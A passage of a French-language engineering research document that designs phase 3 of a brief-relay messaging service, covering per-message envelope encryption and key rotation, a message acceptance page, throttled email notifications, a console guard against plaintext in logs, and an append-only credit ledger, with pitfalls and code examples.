- **Rotation** : ajouter `k2` à `keys`, passer `current` à `k2`, redéployer ; les anciennes enveloppes s'ouvrent toujours (`open` cherche une enveloppe dont la clé est dans l'anneau). Tâche de ré-enveloppement `rewrap` (le contenu n'est pas touché, seule l'enveloppe change) puis retrait de `k1` de l'anneau ; `open` d'une enveloppe orpheline échoue avec `vault_no_usable_wrap`. `[VERIFIED: scratch workerd run]` rotation k1 -> k2 -> retrait de k1, avec les trois assertions. Un test de la phase impose que le script de ré-enveloppement soit idempotent et reprenable par lots.
- **Limite honnête (à écrire telle quelle)** : le serveur détient la KEK, donc il peut déchiffrer ; ce que l'on garantit est le chiffrement au repos, la clé par message et l'absence de clair dans les journaux et la base. Pas « de bout en bout » (cf. PLAT-03, Zoom / FTC dans REQUIREMENTS.md « Out of Scope »).
- **`age-encryption` : pas maintenant.** Le seul besoin hors WebCrypto est un DEK scellé pour une clé d'appareil (inbox scellée, phase 9). `message_key.kind='device'` lui réserve la place.

### Pattern 5 : Page web de message, porte d'acceptation hors modèle (RECV-02, RECV-06)

C'est la réponse au drapeau de recherche « surface d'acceptation hors modèle sur chaque appareil » : la surface est une URL ouverte dans un navigateur, donc identique sur mobile, Desktop et Claude Code ; il n'y a rien d'autre à construire par appareil. Le seul point de friction est la session : le lien de l'e-mail ouvre souvent le navigateur intégré de l'application de messagerie, sans cookie, donc sans session -> l'utilisateur passe par `/connexion?next=/messages/<id>` et le code e-mail de la phase 2. Ne jamais créer de session depuis le lien (PITFALLS « Magic link that signs the holder in : account takeover »).

- `GET /messages/:id` : session requise ; utilisateur = destinataire ou expéditeur, sinon 404 ; **aucune écriture** (aperçus de lien, scanners). État `delivered` côté destinataire : fiche de confiance (pattern « trust-critical » du UI-SPEC) = qui (e-mail vérifié, nom), taille, date, puis **aperçu** = titre + 600 premiers caractères de l'objectif dans une boîte `.untrusted` sous l'étiquette « Écrit par {nom}, contenu non vérifié », puis conséquence en clair (« Accepter permet à votre Claude de lire ce message »), puis deux boutons de même taille « Accepter ce message » / « Refuser ce message ». Règle `[ASSUMED]` (A5) : texte complet et copie seulement après acceptation (le critère de réussite 4 dit « après acceptation, il lit et copie »).
- `POST /messages/:id/accepter` et `/refuser` : contrôle `Origin === PUBLIC_BASE_URL` avant tout travail (modèle `authorize.tsx` / `handler.ts`), session, puis `UPDATE message SET state='accepted', accepted_at=?, accepted_via='web' WHERE id=? AND recipient_id=? AND state='delivered' AND expires_at>?` ; `meta.changes` : `1` / `0` / `0` pour premier appel / second / mauvais utilisateur `[VERIFIED: scratch workerd run]` -> redirection PRG vers `GET /messages/:id`. Un `CHECK (state IN ('delivered','accepted','refused','read','recalled','expired'))` couvre aussi les états de la phase 4 et 5 `[VERIFIED: scratch workerd run]` (un état inconnu lève `CHECK constraint failed`).
- État `accepted` : texte complet reconstruit par `Vault.open` puis la sérialisation canonique est recalculée et son SHA-256 comparé au `content_sha256` stocké (refus si différent : corruption ou bug). Affichage : sections (titre, Objectif, Contexte, …) en texte échappé, plus un bloc « Copier le brief » = `<textarea readonly>` contenant exactement la sérialisation canonique, plus lien de téléchargement `GET /messages/:id/original.md` (`Content-Type: text/markdown; charset=utf-8`, `Content-Disposition: attachment; filename="brief-<id>.md"`, `X-Content-Type-Options: nosniff`, `Content-Security-Policy: default-src 'none'; sandbox`), plus « Voir l'original » = empreinte SHA-256 affichée en entier à côté de celle du reçu.
- **Rendu : texte échappé, pas de Markdown en phase 3.** `02-UI-SPEC.md` règle 5 : « Never rendered as HTML or Markdown, no autolinking, no remote images ». C'est aussi la seule option qui garantit que « ce qu'on lit = ce qu'on copie = ce qui est haché ». markdown-it (voir Stack) est un repli vérifié si le porteur change d'avis, avec les règles `image` et `link` désactivées.
- **Caractères invisibles** : le texte stocké est brut ; l'affichage remplace les caractères de contrôle de format (Unicode `Cf`, dont les contrôles bidirectionnels U+202A-202E, U+2066-2069 et les caractères Tag U+E0000-E007F) par un repère visible `⟦U+202E⟧` et affiche un avertissement « Ce message contient N caractères invisibles ». Le texte du `<textarea>` et du téléchargement reste l'original (l'empreinte porte sur lui). L'assainissement à la lecture par Claude est la phase 4 (RECV-05).
- Expéditeur : même route, rôle expéditeur -> lecture seule de ce qui est parti (sections + empreinte), sans boutons : recommandé pour détecter une paraphrase du modèle (PITFALLS Pitfall 13) ; coût marginal. Le suivi livré/accepté/lu reste la phase 5.
- En-têtes : ceux du `02-UI-SPEC.md` (CSP `default-src 'none'; style-src 'self'; font-src 'self'; img-src 'self'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'`, `Cache-Control: no-store`, `Referrer-Policy: no-referrer`, `X-Frame-Options: DENY`, `noindex`).

### Pattern 6 : Notification e-mail par boîte d'envoi (RECV-01)

- **Boîte d'envoi** : une ligne `notification(id, message_id UNIQUE?, user_id, kind, state, attempts, created_at, sent_at, error_class)` écrite dans le MÊME lot que le message (`state='pending'`, ou `'suppressed'` si une règle de limitation s'applique, calculée dans l'`INSERT … SELECT`). Après le lot : `ctx.waitUntil(dispatchNotification(...))` revendique la ligne (`UPDATE … SET state='sending' WHERE id=? AND state='pending'`), envoie par l'`EmailSender`, marque `sent` ou `failed` (classe d'erreur seulement). `[VERIFIED: scratch workerd run]` le travail `waitUntil` s'achève après le retour de `SELF.fetch` et son effet est visible dans le test avec `vi.waitFor` (jamais immédiatement après la réponse). Un balayage de reprise (lignes `pending` / `sending` de plus de 5 minutes) est un Cron de la phase 5 ; en phase 3 une ligne `failed` n'empêche ni la livraison ni la lecture sur `/messages`.
- **`ctx` doit atteindre le cas d'usage** : `mcpApiHandler.fetch(request, env, ctx)` le reçoit déjà `[VERIFIED: apps/server/src/mcp/handler.ts]` ; l'ajouter à `McpExtra`. Dépend de la forme finale du gestionnaire en phase 2.
- **Contenu (règles)** : objet fixe `Nouveau message sur {PRODUCT_NAME}` ; corps : l'e-mail vérifié de l'expéditeur (jamais choisi par lui au sens d'un texte libre), la taille, un seul lien `${PUBLIC_BASE_URL}/messages/<id>`, la phrase « Ouvrez-le pour voir l'aperçu, l'accepter ou le refuser. », le pied de page du `02-UI-SPEC.md`. Le nom d'affichage de l'expéditeur n'est inclus que s'il passe `^[\p{L}\p{M}' .-]{2,60}$`. Jamais un extrait du brief, jamais le titre, aucun suivi d'ouverture ni de clic, aucune image, un seul lien (même hôte). Raison : tout texte écrit par l'expéditeur dans un e-mail de NOTRE domaine est un vecteur d'hameçonnage ; PITFALLS.md « Platform-sent invite emails with sender's free text : Never ».
- **Limitation** (anti-bombardement) : pas d'e-mail si une notification `pending|sent` existe déjà pour le même couple (expéditeur, destinataire) depuis moins de 10 minutes, ni au-delà de 10 e-mails par heure par destinataire `[ASSUMED]` (A9) ; le message reste livré et visible sur `/messages`.
- **Délivrabilité** : sous-domaine d'envoi dédié, SPF, DKIM, DMARC ; la page Resend recommande `a subdomain instead of the root domain` pour `protect the sending reputation of your transactional emails` et de garder le suivi désactivé pour les e-mails transactionnels `[CITED: resend.com/docs/dashboard/domains/introduction]`. Limite d'API : `10 requests per second per team`, réponse 429 `[CITED: resend.com/docs/api-reference/introduction]` ; en-tête `Idempotency-Key` (256 caractères, expire après 24 h) `[CITED: resend.com/docs/api-reference/emails/send-email]` : utiliser l'identifiant de notification. Offre gratuite 100 e-mails par jour (STACK.md, source unique) `[ASSUMED]`.

### Pattern 7 : Filtrage des journaux au niveau du transport (SEC-01, critère 5)

Constat (lu cette session) : le puits de journalisation n'est pas que `log.ts`. `hono-base.js:21` : `console.error(err);` est le gestionnaire d'erreur par défaut de Hono ; `oauth-provider.js:4837` : `console.warn(`CIMD fetch failed for ${clientId}:`, error instanceof Error ? error.message : error);` ; `oauth-provider.js:2772` : `onError: ({ status, code, description }) => console.warn(`OAuth error response: ${status} ${code} - ${description}`)` ; le SDK MCP : `console.warn(`[mcp-sdk] tool '${name}' carries an invalid x-mcp-header declaration …`)`. Aucun ne reçoit de contenu aujourd'hui, mais n'importe quel `throw new Error(<contenu>)` du code de la phase 3 serait imprimé.

- **Garde de console** (`src/console-guard.ts`, premier import de `index.ts`, donc évaluée avant les bibliothèques) : remplace `console.log/info/warn/error/debug/trace/dir/table` ; seul un appel émis par `logEvent` (drapeau synchrone `emitting` posé autour de son `console.log`) passe ; tout autre appel imprime `{"event":"console_suppressed","level":"…"}` sans argument. `[VERIFIED: scratch workerd run]` `console.warn` est réassignable dans workerd (`writable: true, configurable: true`) ; le gestionnaire d'erreur par défaut de Hono (`Error("CANARY-IN-ERROR-MESSAGE")`), un `console.warn` de bibliothèque avec une `Error` en argument, un `console.error({ body })` et un `console.log("CANARY-PLAIN")` n'ont laissé aucun canari ; la ligne `logEvent` passe.
- **Complément** : un `app.onError` explicite qui ne journalise que `{event:"unhandled_error", errorClass}` (nom de classe validé) et répond un 500 générique ; `try/catch` autour de chaque `waitUntil` ; ne jamais interpoler du contenu dans un message d'erreur ; l'exception de `ctx.waitUntil` non interceptée serait journalisée par workerd avec son message.
- **Ce que la garde ne couvre pas** : le tail `wrangler tail` montre aussi l'URL de chaque requête (les jetons d'invitation sont dans le chemin) : acceptable car non persisté (`observability.enabled: false`), mais jamais dans `logEvent` (les gabarits `/invitations/:token` et `/messages/:id` sont des gabarits) ; une exception hors de notre code (plantage de workerd) est hors de portée.
- **Tests** : voir Pitfall 9 : les tests doivent capter la sortie APRÈS la garde, via un puits injectable.

### Pattern 8 : Registre de crédits en ajout seul (CRED-01)

- `credit_ledger(id INTEGER PK AUTOINCREMENT, user_id, kind, delta, ref_id, created_at, UNIQUE(kind, ref_id)) STRICT` ; `kind IN ('send','grant','purchase','refund','adjustment')` (les types futurs sont déjà permis) ; `CHECK (delta <> 0)`. La phase 3 n'écrit que `kind='send', delta=-1, ref_id=<messageId>`. Pas de blocage : aucun contrôle de solde.
- **Compteur visible** : `SELECT COALESCE(-SUM(delta), 0) FROM credit_ledger WHERE user_id=?1 AND kind='send'` (index `(user_id, kind)`), affiché sur `/messages` (« Envois effectués : N ») et renvoyé dans le reçu. Le critère « augmente d'une seule unité » se teste par deux appels identiques.
- **Protection** : déclencheurs `BEFORE UPDATE … RAISE(ABORT,'ledger_append_only')` et `BEFORE DELETE … WHEN EXISTS (SELECT 1 FROM "user" WHERE id = OLD.user_id)`. `[VERIFIED: scratch workerd run]` en émulation locale : `UPDATE` et `DELETE` échouent avec `ledger_append_only … SQLITE_CONSTRAINT_TRIGGER` ; après suppression du compte, l'effacement des lignes orphelines est permis (`ledger=3` puis `0`) : c'est ce que demandera l'effacement RGPD. Le prise en charge des déclencheurs par le vrai D1 de production n'a pas de page de documentation confirmant (recherche faite : aucune mention explicite) `[ASSUMED]` (A8) : le fichier de migration est séparé pour pouvoir le retirer, et le garde-fou applicatif (aucune instruction `UPDATE`/`DELETE` sur `credit_ledger` dans `src/`, test de recherche textuelle) reste la protection de base. Pas de `FOREIGN KEY` du registre vers `user` (sinon la suppression du compte serait bloquée).
- **Débit seulement sur livraison confirmée** : la ligne de registre est dans le lot du message ; une erreur annule tout (PITFALLS Pitfall 17 : « Debit on confirmed delivery only, idempotent »).

### Anti-Patterns to Avoid
- **Changer un état sur un `GET`** (page de message, page d'invitation) : les scanners et les aperçus de lien le déclenchent.
- **Un outil MCP qui accepte, lit ou liste tout** : aucun outil de phase 3 ne touche `state` ; `find_contacts` n'a pas de mode « tout ».
- **Un identifiant de message aléatoire + lecture préalable pour l'idempotence** : course entre deux appels ; préférer l'identifiant déterministe.
- **`structuredContent` pour les échecs** : réécrit en erreur de validation par le SDK.
- **Du texte écrit par l'expéditeur dans l'e-mail, l'objet, le nom d'un fichier ou une description d'outil.**
- **`console.*` ou `throw new Error(contenu)`** : la garde est un filet, pas une licence.
- **Un `CHECK` fermé sur `message_key.kind`** : forcerait une reconstruction de table en phase 9.
- **`ON DELETE CASCADE` ou clé étrangère du registre vers `user`** : bloque ou détruit le registre.
- **Rendre le brief en Markdown/HTML sur la page** : casse « ce qu'on lit = ce qui est haché » et ouvre un canal d'exfiltration par image.

## Don't Hand-Roll

| Problem | Don't Build | Use Instead | Why |
|---------|-------------|-------------|-----|
| Primitives de chiffrement | Un chiffrement maison, un format binaire à nonce implicite | WebCrypto AES-256-GCM + HKDF + SHA-256 natifs (module `vault/` de 60 lignes) | Un seul code touche le clair ; AAD lie chaque chiffré/enveloppe à son message `[VERIFIED: scratch workerd run]` |
| Aléa, jetons d'invitation | `Math.random`, UUID v4 comme secret | `crypto.getRandomValues(32 octets)` | 256 bits ; UUID v4 = 122 bits et souvent journalisé |
| Comparaison de secrets | `===` sur jetons | Condensat SHA-256 + recherche par index unique ; `crypto.subtle.timingSafeEqual` sur condensats pour les preuves HMAC | Idiome déjà présent dans `spike/identity.ts` (phase 1) |
| Idempotence de l'envoi | Verrous, tables de « requêtes en cours » | Identifiant déterministe + `INSERT OR IGNORE` dans `db.batch` | Transactionnel, sans course, testé |
| Limitation de débit de l'envoi (SEND-05) | Compteurs maison | Phase 4 | Ne pas anticiper ; en phase 3 seule la limitation d'e-mail (Pattern 6) |
| Rendu Markdown | Un analyseur maison | Aucun en phase 3 ; sinon `markdown-it` avec règles désactivées | Voir Stack |
| Normalisation des noms | Tables de translittération | `String.prototype.normalize('NFKD')` + `\p{M}` | Natif |
| Courriel | Client SMTP | `EmailSender` de la phase 2 | Seam existante |
| Garde de journaux par bibliothèque | Patcher chaque bibliothèque | Garde unique sur `console` | Couvre aussi le code futur |

**Key insight :** les risques de cette phase sont le câblage (identifiants, états, en-têtes, ordre d'import, liste d'autorisation de `next`) et la fuite de texte tiers, pas la cryptographie.

## Runtime State Inventory

Phase de création, pas de renommage : omis, sauf une remarque. Les grants KV de la phase 2 n'ont pas à être touchés ; aucune donnée existante à migrer (aucune base déployée : plan 01-07 non exécuté).

## Common Pitfalls

### Pitfall 1 : Le « même message » n'est pas la même clé d'idempotence
**What goes wrong :** le modèle renvoie après une erreur avec une nouvelle `idempotency_key` ; double envoi, double crédit.
**Why :** la clé est générée par le modèle, pas par le client MCP.
**How to avoid :** clé effective de repli dérivée du contenu et du destinataire (Pattern 3) ; test « deux appels sans clé identiques » et « deux appels avec clés différentes et même contenu le même jour ».
**Warning signs :** `sendsTotal` qui augmente de 2 pour un seul geste.

### Pitfall 2 : Réutilisation d'une clé après purge (phase 5)
Voir Pattern 3, corollaire : ne jamais supprimer la ligne `message`, seulement détruire le chiffré et ses enveloppes.

### Pitfall 3 : Un lien d'invitation transféré à la mauvaise personne
**How to avoid :** confirmation de l'invitant (Pattern 1 étape 4) ; l'invité ne voit l'identité de l'invitant qu'avec une session ; jeton haché au repos ; expiration 7 jours ; usage unique par `UPDATE` conditionnel.

### Pitfall 4 : `GET` qui change l'état
Scanners, aperçus de messagerie et de messageries instantanées déclenchent des `GET`. Test : appeler `GET /invitations/:token` et `GET /messages/:id` dix fois ; l'état en base ne change pas (comparaison d'instantanés des tables).

### Pitfall 5 : Texte du modèle ou d'un tiers pris pour une instruction
Les noms de contacts (`user.name`) sont des textes écrits par un tiers qui atterrissent dans le contexte du Claude de l'expéditeur via `find_contacts` / les messages d'erreur. Restreindre le jeu de caractères (`^[\p{L}\p{M}' .-]{2,80}$`) à la saisie dans `/bienvenue` (phase 2) ET filtrer à la sortie des outils (`safeLabel()`), garder les noms dans des champs de données, ne jamais les mettre dans une description. Dépend de la validation de `/bienvenue` en phase 2 : voir "Dépendances de la phase 2".

### Pitfall 6 : Comportements du SDK qui surprennent
`[VERIFIED: scratch workerd run]` : une valeur trop longue donne `Input validation error: Invalid arguments for tool send_x: body: Too big: expected string to have <=5 characters` (aucune valeur recopiée) ; un argument manquant donne `to: Invalid input: expected string, received undefined` ; un résultat non conforme à l'`outputSchema` devient `Output validation error` ; la réponse est en flux `event: message` même pour un seul résultat. Conséquence : les tests d'outil doivent décoder le flux (le helper `mcpRpc` de la phase 1 le fait déjà) ; les bornes de taille sont des erreurs lisibles pour le modèle.

### Pitfall 7 : Copie qui ne correspond pas à l'empreinte
Un `<textarea>` supprime un saut de ligne initial et normalise `\r\n` en `\n`. La sérialisation canonique commence toujours par `# ` (jamais par un saut de ligne) et ne contient que des `\n` : à l'entrée, `\r\n` et `\r` sont convertis en `\n` AVANT le calcul de l'empreinte, et cette étape fait partie de la définition de la sérialisation canonique (version `canon_v = 1`). Rejeter : caractères de contrôle C0/C1 sauf `\t` et `\n`, NUL, substituts isolés (`!str.isWellFormed()` `[VERIFIED: scratch workerd run]`). Ne PAS normaliser Unicode (NFC) : cela changerait le texte.

### Pitfall 8 : Un lot D1 contient au plus 100 paramètres liés par requête
`"Maximum bound parameters per query" = "100"` `[CITED: developers.cloudflare.com/d1/platform/limits/]` ; `INSERT message` en a ~14, large marge. Un BLOB de 1,5 Mo est accepté par l'émulateur local (`1.5MB blob err=` vide) mais le plafond de production est 2 Mo : le plafond de 20 000 caractères (<= ~80 Ko) laisse une marge de 25 ; ajouter une garde `ciphertext.length <= 1 000 000`.

### Pitfall 9 : Les tests d'espionnage de console contournent la garde
`captureConsole()` (test/helpers/oauth-flow.ts) remplace `console.*` par un espion SANS rappel : si la garde est active elle est écrasée, et si la garde s'installe après l'espion (premier `SELF.fetch` après `captureConsole`), elle écrase l'espion et le test capte zéro ligne en réussissant à vide. À faire : la garde expose un puits (`installConsoleGuard(console, sink)`) et un `setConsoleSink()` pour les tests ; `captureConsole()` est réécrite pour capter le puits (donc la sortie APRÈS filtrage, ce que la plateforme recevrait) ; un témoin positif (une ligne `logEvent` attendue) empêche le test à vide. `test/log.test.ts` existant (qui vérifie `lines` de longueur 1) détectera l'écrasement.

### Pitfall 10 : Session absente dans le navigateur intégré de la messagerie
Le destinataire qui ouvre le lien depuis l'application de messagerie n'a pas de cookie : prévoir le trajet `next=/messages/<id>` jusqu'au bout du code e-mail, et une session de 30 jours (phase 2 A1) pour que ce soit rare. Ne jamais contourner par un lien qui connecte.

### Pitfall 11 : Le registre de gabarits de journalisation est strict
`log.ts` : « A later plan that adds a route adds its template here and in routeTemplate(), nowhere else. » et `test/log.test.ts` exige un chemin d'exemple par gabarit (`expect(sample, `no sample path for template ${template}`).toBeDefined()`). Ajouter dans la même tâche : gabarits `/contacts`, `/messages`, `/invitations/:token`, `/messages/:id`, `/messages/:id/:action`, `/messages/:id/original.md`, `/contacts/invitations`, `/contacts/demandes/:id/:action`, leurs regex et leurs chemins d'exemple ; les nouveaux champs d'événement (`tool: send_message` est déjà couvert par `TOOL_NAME`) ; `unhandled_error`, `console_suppressed`.

### Pitfall 12 : La promesse de confidentialité change de temps
`CONFIDENTIALITY_STATEMENT_FR` est au futur (« sera chiffré … ») depuis la phase 1 ; STATE.md : « phase 3 switches the constant to the present tense when per-message keys and expiry ship ». L'expiration effective n'arrive qu'en phase 5 : ne passer au présent que la partie livrée (chiffrement au repos, clé par message) ; la phrase sur l'expiration reste au futur. Un test garde la constante unique (pas de copie de texte).

### Pitfall 13 : Rotation oubliée = messages illisibles
Retirer `k1` de l'anneau avant d'avoir ré-enveloppé tout le monde rend les messages illisibles. Le script de rotation interroge `SELECT count(*) FROM message_key WHERE kind='kms' AND key_ref='k1'` et refuse de continuer si le compte n'est pas 0 ; la procédure est écrite dans le dossier de phase (runbook court).

### Pitfall 14 : Comparer un nom, pas une identité
`find_contacts` / `send_message` renvoient l'e-mail vérifié ; un contact peut changer de nom d'affichage après coup. Le reçu cite `contactId` et l'e-mail ; ne pas stocker le nom comme identité.

## Code Examples

Tous les extraits marqués `[VERIFIED: scratch workerd run]` ont été exécutés ; les autres sont des conceptions (marquées).

### 1. Vault (exécuté, `vault.ts` du bac à sable)
```ts
// [VERIFIED: scratch workerd run] round trip, liaison AAD, rotation k1 -> k2 -> k1 retirée
const aadContent = (id: string) => enc.encode(`relay/content/v1|${id}`);
const aadWrap = (id: string, kind: string, ref: string) => enc.encode(`relay/wrap/v1|${id}|${kind}|${ref}`);

export async function seal(ring: Keyring, messageId: string, plaintext: string): Promise<Sealed> {
  const dekRaw = crypto.getRandomValues(new Uint8Array(32));
  try {
    const dek = await crypto.subtle.importKey("raw", dekRaw, "AES-GCM", false, ["encrypt"]);
    const iv = crypto.getRandomValues(new Uint8Array(12));
    const ciphertext = concat(iv, await gcm("encrypt", dek, iv, aadContent(messageId), enc.encode(plaintext)));
    const wiv = crypto.getRandomValues(new Uint8Array(12));
    const wrapped = concat(wiv, await gcm("encrypt", await kek(ring, ring.current), wiv,
      aadWrap(messageId, "kms", ring.current), dekRaw));            // 12 + 32 + 16 = 60 octets
    return { ciphertext, wraps: [{ kind: "kms", keyRef: ring.current, wrapped }] };
  } finally { dekRaw.fill(0); }
}
// open(): trouve une enveloppe kms dont keyRef est dans l'anneau, déchiffre le DEK puis le contenu.
// rewrap(): déchiffre le DEK avec l'ancienne clé, le rechiffre avec ring.current (contenu intact).
// KeyringSchema = z.strictObject({ current: z.string().regex(/^[a-z0-9]{1,16}$/),
//   keys: z.record(z.string().regex(/^[a-z0-9]{1,16}$/), z.base64url().length(43)) })
//   .refine((k) => k.current in k.keys)
```
Le test exécuté a aussi vérifié : le chiffré ne contient pas le canari ; `open` avec un autre `messageId` échoue ; l'échange d'enveloppe entre messages échoue ; après retrait de `k1`, `open` avec l'ancienne enveloppe lève `vault_no_usable_wrap`.

### 2. Schéma D1 : sous-ensemble exécuté, reste en conception
```sql
-- [VERIFIED: scratch workerd run] sous-ensemble ci-dessous exécuté tel quel (STRICT, BLOB, CHECK, triggers)
CREATE TABLE message (
  id TEXT PRIMARY KEY,
  sender_id TEXT NOT NULL REFERENCES "user"("id") ON DELETE CASCADE,
  recipient_id TEXT NOT NULL REFERENCES "user"("id") ON DELETE CASCADE,
  idem_key TEXT NOT NULL,
  state TEXT NOT NULL CHECK (state IN ('delivered','accepted','refused','read','recalled','expired')),
  content_sha256 TEXT NOT NULL CHECK (length(content_sha256) = 64),
  size_chars INTEGER NOT NULL CHECK (size_chars > 0),
  ciphertext BLOB,                       -- NULL après purge (phase 5)
  created_at INTEGER NOT NULL, expires_at INTEGER NOT NULL,
  CHECK (sender_id <> recipient_id), UNIQUE (sender_id, idem_key)
) STRICT;
-- Conception (non exécutée), à ajouter : size_bytes, canon_v, accepted_at, refused_at, read_at,
-- recalled_at, purged_at, accepted_via TEXT ('web'), index (recipient_id, created_at), (sender_id, created_at)
CREATE TABLE message_key (
  message_id TEXT NOT NULL REFERENCES message(id) ON DELETE CASCADE,
  kind TEXT NOT NULL CHECK (length(kind) BETWEEN 1 AND 16),   -- PAS de liste fermée
  key_ref TEXT NOT NULL, wrapped BLOB NOT NULL, created_at INTEGER NOT NULL,
  PRIMARY KEY (message_id, kind, key_ref)
) STRICT;
CREATE TABLE credit_ledger (
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id TEXT NOT NULL,       -- pas de clé étrangère
  kind TEXT NOT NULL CHECK (kind IN ('send','grant','purchase','refund','adjustment')),
  delta INTEGER NOT NULL CHECK (delta <> 0), ref_id TEXT NOT NULL, created_at INTEGER NOT NULL,
  UNIQUE (kind, ref_id)
) STRICT;
-- 0007 (fichier séparé) :
CREATE TRIGGER credit_ledger_no_update BEFORE UPDATE ON credit_ledger
  BEGIN SELECT RAISE(ABORT, 'ledger_append_only'); END;
CREATE TRIGGER credit_ledger_no_delete BEFORE DELETE ON credit_ledger
  WHEN EXISTS (SELECT 1 FROM "user" WHERE id = OLD.user_id)
  BEGIN SELECT RAISE(ABORT, 'ledger_append_only'); END;
-- Conception (non exécutée) : contact_invitation(id, inviter_id, token_hash UNIQUE, state CHECK
--   ('open','claimed','confirmed','declined','revoked','expired'), invitee_id, created_at, expires_at,
--   claimed_at, resolved_at, CHECK(inviter_id <> invitee_id)) ; contact(owner_id, contact_user_id,
--   status CHECK('active','blocked','removed'), created_at, PRIMARY KEY(owner_id, contact_user_id),
--   CHECK(owner_id <> contact_user_id)) ; notification(id PK, message_id, user_id, kind CHECK
--   ('message_received','contact_request'), state CHECK('pending','sending','sent','failed','suppressed'),
--   attempts, created_at, sent_at, error_class)
```
Les noms `"user"("id")` supposent la table Better Auth de la phase 2 (`0002_auth.sql`, colonne `id TEXT`) `[VERIFIED: 02-RESEARCH.md Code Example 7]` ; vérifier après le code de la phase 2.

### 3. Lot d'envoi idempotent (conception exécutée en partie)
```ts
// [VERIFIED: scratch workerd run] OR IGNORE x3 -> 1 message, 1 enveloppe, 1 ligne de registre
const id = await messageId(senderId, effectiveKey);                       // sha256 tronqué, base64url
const [msgIns, wrapIns, ledgerIns, notifIns] = await db.batch([
  db.prepare(`INSERT OR IGNORE INTO message (id, sender_id, recipient_id, idem_key, state, content_sha256,
              size_chars, size_bytes, canon_v, ciphertext, created_at, expires_at)
              VALUES (?1,?2,?3,?4,'delivered',?5,?6,?7,1,?8,?9,?10)`).bind(...),
  db.prepare(`INSERT OR IGNORE INTO message_key (message_id, kind, key_ref, wrapped, created_at)
              VALUES (?1,'kms',?2,?3,?4)`).bind(id, wrap.keyRef, wrap.wrapped, now),
  db.prepare(`INSERT OR IGNORE INTO credit_ledger (user_id, kind, delta, ref_id, created_at)
              VALUES (?1,'send',-1,?2,?3)`).bind(senderId, id, now),
  db.prepare(`INSERT OR IGNORE INTO notification (id, message_id, user_id, kind, state, attempts, created_at)
              SELECT ?1, ?2, ?3, 'message_received',
                     CASE WHEN EXISTS (/* même couple < 10 min */) OR (SELECT count(*) /* < 1 h */) >= 10
                          THEN 'suppressed' ELSE 'pending' END, 0, ?4`).bind(...),
]);
const created = msgIns.meta.changes === 1;   // sinon : doublon -> relire la ligne, comparer content_sha256
```
Sur un doublon, les quatre instructions sont des no-ops cohérents : le message et son enveloppe viennent du premier appel (clé primaire `(message_id, kind, key_ref)` pour l'enveloppe), et le chiffré et la DEK du second appel sont jetés ensemble. Le chiffré du premier appel reste donc toujours lisible avec SON enveloppe : ne jamais mélanger le chiffré d'un appel avec l'enveloppe d'un autre (le test vérifie `Vault.open` après trois envois identiques, ce que le prototype exécuté n'a pas couvert : le lot testé portait un BLOB fictif).

### 4. Sérialisation canonique et reçu
```ts
// packages/shared/src/brief.ts  (conception) — fonction pure, version figée, partagée serveur / extension / site
export const CANON_VERSION = 1;
export function canonicalBriefMarkdown(b: Brief): string {
  const lf = (s: string) => s.replace(/\r\n?/g, "\n");
  return ["# " + lf(b.title), "", "## Objectif", lf(b.objective), "", "## Contexte", lf(b.context), "",
    "## Décisions", lf(b.decisions), "", "## Contraintes", lf(b.constraints), "",
    "## Questions ouvertes", lf(b.openQuestions), ""].join("\n");
}
// sha256Hex(utf8(canonicalBriefMarkdown(brief))) = content_sha256 ; sizeBytes = utf8 length ;
// sizeChars = [...text].length (points de code). Le texte chiffré est le JSON {v:1, ...champs}.
// Après Vault.open : recalculer canonicalBriefMarkdown(champs) et comparer à content_sha256.
```
Le titre est dans le chiffré (c'est un texte écrit par l'expéditeur) : il n'y a AUCUNE colonne claire de contenu. `content_sha256`, `size_chars`, `size_bytes` sont en clair `[ASSUMED]` (A7) : requis pour le reçu et la page ; un lecteur de la base pourrait confirmer une hypothèse sur un contenu à faible entropie, risque jugé faible pour des briefs.

### 5. Test de surface d'outils et de non-fuite (conception)
```ts
// tool-surface.test.ts : tools/list == exactement ['find_contacts','ping','send_message','whoami'] (+ outils de sonde si conservés)
//   et aucun outil n'est readOnly=false hors send_message ; send_message: destructiveHint true, nom <= 64.
// no-plaintext.test.ts : envoyer un brief dont chaque champ contient CANARY7F3A91 ; ensuite
//   - sortie du puits de console : aucun CANARY ; aucun e-mail (outbox) ne contient le canari (ni titre, ni extrait)
//   - pour chaque table (sqlite_master) : SELECT * ... JSON ne contient pas CANARY ;
//     `SELECT count(*) FROM message WHERE instr(ciphertext, CAST('CANARY7F3A91' AS BLOB)) > 0` = 0
//     (témoin positif : un `INSERT` BLOB en clair dans une table de test est bien détecté : hits=1 [VERIFIED])
```

### 6. Garde de console (exécutée)
```ts
// [VERIFIED: scratch workerd run] — src/console-guard.ts, premier import de index.ts
let emitting = false;
export function emitAllowed(fn: () => void) { emitting = true; try { fn(); } finally { emitting = false; } }
export function installConsoleGuard(target: Console, sink: Pick<Console, "log">): () => void { /* remplace chaque niveau :
  if (emitting && level === "log" && args.length === 1 && typeof args[0] === "string") sink.log(args[0]);
  else sink.log(JSON.stringify({ event: "console_suppressed", level })) ; retourne la fonction de restauration */ }
// log.ts : logEvent() enveloppe son console.log dans emitAllowed(...)
```

## State of the Art

| Old Approach | Current Approach | When Changed | Impact |
|--------------|------------------|--------------|--------|
| Jeton d'invitation consommé sur `GET` | Page à bouton, consommation sur `POST` | pratique courante des liens en messagerie | Insensible aux scanners |
| `AES-KW` pour envelopper | AES-GCM avec AAD | — | Liaison de l'enveloppe au message |
| Chiffrer dans un objet R2 séparé | BLOB dans D1 tant que le brief est court | décision de phase | Atomicité avec le registre |
| `McpAgent` / sessions MCP | `createMcpHandler(factory)` sans état | SDK v2 | Rien à ajouter en phase 3 |
| `@react-email/components` | paquet `react-email` | React Email 6 | Non utilisé en phase 3 |

**Deprecated/outdated :** la ligne « Chiffré dans R2 » de STACK.md vaut pour les fichiers, pas pour les briefs de la phase 3 ; la ligne « Drizzle » de STACK.md est déjà écartée par la phase 2 (SQL brut).

## Assumptions Log

| # | Claim | Section | Risk if Wrong |
|---|-------|---------|---------------|
| A1 | Durée de vie par défaut d'un message 30 jours (`expires_at` posé dès la création ; lecture refusée après) | Pattern 3/5 | Faible : la phase 5 (RECV-07) fixe la valeur ; seule une constante change |
| A2 | Bornes du brief : 20 000 points de code au total, bornes par champ du Pattern 2 | Pattern 2 | Moyen : mesures réelles (plan 01-07) non faites ; trop haut = envois tronqués par le modèle, trop bas = brief refusé |
